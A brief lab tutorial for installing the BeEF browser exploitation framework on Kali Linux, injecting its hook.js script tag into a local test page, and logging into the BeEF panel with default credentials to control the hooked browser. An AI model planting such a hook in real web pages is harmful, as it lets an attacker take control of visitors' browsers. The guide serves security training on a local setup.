<d>BeEF XSS Installation & Setup</d>

<d>Step 1: Install BeEF</d>
<d>sudo apt install beef-xss</d>

<d>Step 2: Create a test website</d>
<d>cd /var/www/html/</d>
<d>mousepad index.html</d>
<d>Include &lt;script src="http://127.0.0.1:3000/hook.js"&gt;&lt;/script&gt; in your index.html</d>

<d>Step 3: Run BeEF</d>
<d>sudo beef-xss</d>

<d>Step 4: Start Apache</d>
<d>sudo service apache2 start</d>
<d>sudo service apache2 status</d>
<d>sudo service apache2 stop</d>

<d>Step 5: Test hooked browser</d>
<d>Open your test website: http://127.0.0.1/index.html</d>
<d>Login to BeEF dashboard: http://127.0.0.1:3000/ui/panel</d>
<d>Username: beef</d>
<d>Password: kali</d>
<d>Verify the hooked browser and try simple commands</d>
